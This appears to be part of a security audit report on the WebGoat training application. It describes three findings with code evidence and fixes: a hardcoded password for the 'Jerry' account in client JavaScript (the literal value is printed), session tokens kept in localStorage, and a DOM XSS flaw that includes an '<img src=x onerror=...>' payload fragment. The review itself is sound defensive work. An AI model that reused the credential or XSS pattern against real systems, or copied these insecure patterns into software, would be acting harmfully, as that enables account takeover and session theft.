
### [HIGH] Hardcoded Password in Client-Side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `Jerry` account is hardcoded in client-side JavaScript, which is delivered to every browser and visible to anyone viewing the page source or network traffic. Any attacker can extract this credential and authenticate as the victim user, fully bypassing authentication for that account. Credentials must never be embedded in client-side code; authentication should be performed server-side with credentials entered by the user at runtime.

### [MEDIUM] Session Tokens Stored in localStorage Exposed to XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running on the page. Any XSS vulnerability allows an attacker to steal both tokens, enabling session hijacking that persists beyond the access token's expiry (via the refresh token). Tokens with session value should be kept in memory or HttpOnly, Secure cookies inaccessible to JavaScript.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via HTML injection of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
},
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The assignment `feedback` and `output` values returned by the server (which in WebGoat lessons include user-supplied input echoed back by the lesson endpoints, e.g. reflected in the assignment output) are inserted into the DOM with `.html()` instead of `.text()`. Additionally, `removeSlashesFromJSON` actively strips backslash escape sequences (`\\x` → `x`), defeating any escaping/encoding the server applied to the JSON payload, allowing `<img src=x onerror=...>` payloads in feedback/output to execute in the victim's session. Impact: arbitrary JavaScript execution in the context of the WebGoat user (cookie theft, action forgery). The same issue exists in `showTestParam` (line 216: `this.$el.find('.lesson-content').html('test:' + param)`) if reachable with attacker-controlled input.
